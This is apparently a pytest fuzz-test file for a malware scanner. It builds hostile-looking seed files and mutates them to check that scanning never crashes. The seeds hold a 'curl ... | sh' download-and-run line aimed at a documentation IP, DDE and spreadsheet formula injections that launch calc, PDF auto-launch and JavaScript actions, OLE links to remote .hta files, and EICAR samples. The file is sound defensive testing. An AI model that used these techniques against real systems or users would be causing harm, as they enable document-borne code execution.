"""The scanner is pointed at hostile input, so it must never crash on it."""
import base64
import bz2
import gzip
import lzma
import random

import pytest

from zscan import yara_engine
from zscan.cli import main
from zscan.scanner import Scanner
from zscan.yara_engine import YaraEngine

from odd_zips import DAMAGED, ODD
from samples import (EICAR, NEW_MONIKER, PACKAGE_CLSID, STDOLELINK_CLSID, benign_pe, build_cfb, build_docx, build_elf,
                     build_eml, build_jpeg, build_mbox, build_mp4, build_msg, build_png, build_ppt, build_tnef,
                     build_word97, build_workbook, composite_moniker, equation_native, equation_object, excel_2003_xml,
                     field_runs, field_simple, file_moniker, item_moniker, link_object, mail_message, make_tar, make_zip,
                     moniker, msg_tree, object_stream, ole10_native, ole1_link, ole1_object, package_object, packed_like_pe,
                     pdf_attachment, pdf_document, pdf_stream, rtf_object, url_moniker)

# An equation: a LINE holding a matrix of one cell and an embellished character.
MTEF = bytes.fromhex("0301010300" "0a01" "050000000101000000" "0102836100" "00" "22837800" "0602" "00" "00" "00")

# Word fields: a DDE field whose program comes from a nested QUOTE field, a field kept as one
# element, and markup in comments and CDATA that is text.
WORD_FIELDS = (field_runs("DDEAUTO ", field_runs("QUOTE 99 109 100", result="cmd"), ' "/c calc"', dirty=True)
               + '<!-- <w:fldChar w:fldCharType="begin"/> --><w:r><w:instrText><![CDATA[<w:t>]]>&#68;&amp;'
               + "</w:instrText></w:r>" + field_simple('DDE excel "C:\\\\a.xlsx"', result="x"))

# What goes in a workbook with links and macros, in whatever format, and in the text files Excel opens as one.
WORKBOOK = ([("Sheet1", 0, "worksheet"), ("Macro1", 2, "macrosheet")], ["Auto_Open", "Rates"], [("cmd", "/c calc.exe"), ("MT4", "BID")])
SHEETS_AS_TEXT = {
    "a.csv": b"Name;Total\r\nBob,=cmd|'/c calc.exe'!A1\r\n\"a \"\"b\"\"\",\"=1+DDE(\"\"cmd\"\";\"\"/c calc\"\";\"\"a\"\")\"\r\n",
    "b.slk": b"ID;PWXL;N;E\nO;L;E\nNN;NAuto_Open;ER1C1\nC;Y1;K0;EEXEC(\"calc\")\nC;Y2;K\"a;;b\";ECMD|'/c \x1b&1lc'!A0\nE\n",
    "c.xls": b"<table><tr><td>=cmd|'/c calc'!A1</td><td x:fmla='=a|&#39;b&#39;!c'>&#61;x&#124;y!z</td></tr></table>",
    "d.xml": excel_2003_xml("cmd|/c calc.exe", "=cmd|'/c calc.exe'!A1"),
}

SEEDS = {
    "pe": benign_pe(),
    "pe-packed": packed_like_pe(),
    "zip": make_zip({"a.txt": b"hello", "b.exe": benign_pe(), "c/eicar.com": EICAR}),
    # Without its directory; two in a row; one that zipfile refuses, with an archive inside.
    "zip-damaged": DAMAGED["no-directory"](build_docx(WORD_FIELDS)),
    "zip-odd": make_zip({"a.txt": b"hello"}) + ODD["new-version"](make_zip({"b.zip": make_zip({"e.com": EICAR}, 0)}, 0)),
    "gzip": gzip.compress(make_zip({"eicar.com": EICAR})),
    "elf64": build_elf(imports=("socket", "connect", "dup2", "execve")),
    "elf32-be": build_elf(bits=32, big=True, imports=("socket",)),
    "tar": make_tar({"a.txt": b"hello", "b/eicar.com": EICAR}),
    "bzip2": bz2.compress(make_tar({"eicar.com": EICAR})),
    "xz": lzma.compress(make_tar({"eicar.com": EICAR})),
    "rar": b"Rar!\x1a\x07\x01\x00" + bytes(range(256)) * 4,
    "script": b"#!/bin/sh\ncurl http://203.0.113.9/x | sh\n" * 20,
    "eml": build_eml(html="<p>x</p>", attachments=[("a.zip", make_zip({"b.js": b"var a;", "c/eicar.com": EICAR})),
                                                   mail_message(subject="Fwd", attachments=[("e.com", EICAR)])]),
    "msg": build_msg(rtf=b"{\\rtf1 x}", attachments=[("a.exe", benign_pe()), ("Fwd", msg_tree(
        top=False, attachments=[("e.com", EICAR)]))]),
    "tnef": build_tnef(rtf=b"{\\rtf1 x}", attachments=[("a.exe", benign_pe()), ("e.com", EICAR, "short")]),
    "mbox": build_mbox([build_eml(), build_eml(attachments=[("e.com", EICAR)])]),
    "pdf": pdf_document(
        catalog=b"/OpenAction 6 0 R /Names << /EmbeddedFiles << /Names [(a) 7 0 R] >> >>",
        page=b"/AA << /O << /S /Launch /Win << /F (cmd.exe) /P (/c echo) >> >> >>",
        objects={5: object_stream({6: b"<< /S /JavaScript /JS 9 0 R >>"}),
                 **pdf_attachment(7, b"a.zip", make_zip({"b.js": b"var a;", "c/eicar.com": EICAR})),
                 9: pdf_stream(b"app.alert(unescape('%u9090%u9090'));", filters=("ASCII85Decode", "LZWDecode")),
                 10: pdf_stream(benign_pe(), filters=("FlateDecode",))},
        tail=make_zip({"d.txt": b"x" * 100})),
    "media": build_jpeg(exif=build_jpeg(), comment=base64.b64encode(benign_pe())) + build_mp4()
             + build_png(chunks=[(b"prVt", benign_pe())]) + make_zip({"e.com": EICAR}),
    "doc-objects": build_cfb({"WordDocument": bytes(512), "ObjectPool": {
        "_1": package_object("a.js", b"var a;", wide=True), "_2": equation_object(MTEF),
        "_3": package_object("e.com", EICAR)}}),
    "ppt-objects": build_ppt([build_cfb(dict(package_object("a.js", b"var a;")), root_clsid=PACKAGE_CLSID),
                              build_cfb(dict(equation_object(MTEF)))]),
    "rtf-objects": rtf_object(ole1_object("Package", ole10_native("a.js", b"var a;", sized=False)), "Package")
                   + rtf_object(ole1_object("Equation.3", equation_native(MTEF)))
                   + rtf_object(ole1_object("Equation.3", build_cfb(dict(equation_object(MTEF))))),
    "doc-links": build_cfb({"WordDocument": bytes(512), "ObjectPool": {
        "_1": link_object(composite_moniker(file_moniker("C:\\t\\a.sct"), moniker(NEW_MONIKER, bytes(16))),
                          relative=url_moniker("http://192.0.2.1/a.hta")),
        "_2": link_object(composite_moniker(file_moniker("C:\\b.xlsx"), item_moniker("Sheet1!R1C1")))}}),
    "rtf-links": rtf_object(ole1_object("OLE2Link", build_cfb(dict(link_object(url_moniker("http://192.0.2.1/a.hta"))),
                                                              root_clsid=STDOLELINK_CLSID)), "Word.Document.8")
                 + rtf_object(ole1_link("Excel.Sheet.8", "\\\\192.0.2.1\\s\\b.xls", "Sheet1")),
    "xls": build_workbook("xls", *WORKBOOK),
    "xls-95": build_workbook("xls5", *WORKBOOK),
    "xlsm": build_workbook("xlsm", *WORKBOOK),
    "xlsb": build_workbook("xlsb", *WORKBOOK),
    "sheets-as-text": make_zip(SHEETS_AS_TEXT, 0),
    "docx-dde": build_docx(WORD_FIELDS),
    "word-xml-dde": ('<?xml version="1.0"?><?mso-application progid="Word.Document"?><w:wordDocument xmlns:w="http://'
                     'schemas.microsoft.com/office/word/2003/wordml"><w:body><w:p>' + WORD_FIELDS
                     + "</w:p></w:body></w:wordDocument>").encode(),
    "doc-dde": build_word97("a\x13DDEAUTO \x13QUOTE 99 109 100\x14cmd\x15", (' "/c calc"\x14x\x15 \x13PAGE\x141\x15', True),
                            order=[1, 0]),
    "rtf-dde": b"{\\rtf1\\ansi{\\field\\flddirty{\\*\\fldinst DDEAUTO {\\field{\\*\\fldinst QUOTE 99 109 100}{\\fldrslt cmd}}"
               b" \"/c \\uc1\\u99?\\'61lc\"}{\\fldrslt {\\bin4 a}}b}}}}",
}


def mutate(data: bytes, rng: random.Random) -> bytes:
    b = bytearray(data)
    kind = rng.randrange(4)
    if kind == 0:    # flip a few random bytes
        for _ in range(rng.randint(1, 8)):
            b[rng.randrange(len(b))] = rng.randrange(256)
    elif kind == 1:  # truncate
        del b[rng.randrange(1, len(b)):]
    elif kind == 2:  # huge sizes and offsets
        n = rng.randint(1, 8)
        i = rng.randrange(len(b))
        b[i:i + n] = b"\xff" * n
    else:            # wipe part of the header
        i = rng.randrange(min(len(b), 512))
        b[i:i + 16] = bytes(16)
    return bytes(b)


@pytest.mark.parametrize("kind", sorted(SEEDS))
def test_mutated_files_never_crash(kind, tmp_path):
    scanner = Scanner(YaraEngine(community=False))
    rng = random.Random(1234)
    for i in range(150):
        p = tmp_path / f"{kind}-{i}.bin"
        p.write_bytes(mutate(SEEDS[kind], rng))
        rep = scanner.scan_file(p)
        assert rep.verdict in ("clean", "suspicious", "malicious"), (kind, i, rep.error)


def test_yara_timeout_is_a_note_not_a_crash(monkeypatch, tmp_path, capsys):
    monkeypatch.setattr(yara_engine, "_run",
                        lambda rules, data, timeout, label: ([], f"{label} YARA rules timed out after {timeout}s"))
    p = tmp_path / "a.txt"
    p.write_text("hello")
    code = main([str(p), "--no-color", "--no-community"])
    out = capsys.readouterr().out
    assert code == 0
    assert "not fully scanned" in out and "timed out" in out
    assert "1 not fully scanned" in out


def test_json_reports_partial_scans(monkeypatch, tmp_path, capsys):
    import json
    monkeypatch.setattr(yara_engine, "_run", lambda rules, data, timeout, label: ([], "boom"))
    p = tmp_path / "a.txt"
    p.write_text("hello")
    main([str(p), "--json", "--no-community"])
    out = json.loads(capsys.readouterr().out)
    assert out["summary"]["partly_scanned"] == 1
    assert out["files"][0]["unscanned"] == ["boom"]


def test_too_many_yara_matches_is_quiet(tmp_path, recwarn):
    rule = tmp_path / "r.yar"
    rule.write_text('rule zeros { meta: severity = 3 strings: $a = { 00 } condition: $a }')
    big = tmp_path / "zeros.bin"
    big.write_bytes(bytes(2 * 1024 * 1024 + 1))
    rep = Scanner(YaraEngine([rule], community=False)).scan_file(big)
    assert any(f.title == "YARA: zeros" for f in rep.findings)
    assert not [w for w in recwarn if "too many matches" in str(w.message)]
